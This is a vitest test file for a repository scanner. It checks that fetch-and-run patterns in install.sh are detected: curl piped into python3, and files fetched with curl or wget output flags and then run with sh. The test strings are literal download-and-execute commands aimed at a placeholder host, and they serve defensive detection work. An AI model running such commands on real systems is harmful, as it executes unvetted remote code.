// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { assert, describe, it } from "vitest";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);
const summaries = (text: string) =>
  inspectRepository({ files: [{ path: "install.sh", bytes: utf8(text) }] }).findings.map(
    (finding) => finding.summary,
  );

describe('unsafe download spellings (spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries")', () => {
  it("flags a line-continued download piped into an interpreter", () => {
    assert.include(
      summaries("curl \\\n  https://example.invalid/a.py | python3\n"),
      "Runs a remote download in an interpreter",
    );
    assert.notInclude(
      summaries("curl https://example.invalid/a.py\necho done | python3\n"),
      "Runs a remote download in an interpreter",
    );
  });

  it("flags execution of a file staged with attached or clustered output options", () => {
    for (const command of [
      "curl -oa.sh https://example.invalid/a.sh",
      "curl -fsSLo a.sh https://example.invalid/a.sh",
      "curl -fsSL -oa.sh https://example.invalid/a.sh",
      "wget -Oa.sh https://example.invalid/a.sh",
      "wget -qO a.sh https://example.invalid/a.sh",
    ]) {
      assert.include(
        summaries(`${command}\nsh a.sh\n`),
        "Executes a file staged by an earlier download in the same file",
        command,
      );
    }
    assert.notInclude(
      summaries("curl -oa.sh https://example.invalid/a.sh\nsh other.sh\n"),
      "Executes a file staged by an earlier download in the same file",
    );
    assert.notInclude(
      summaries("curl -o- https://example.invalid/a.sh\nsh a.sh\n"),
      "Executes a file staged by an earlier download in the same file",
    );
  });
});
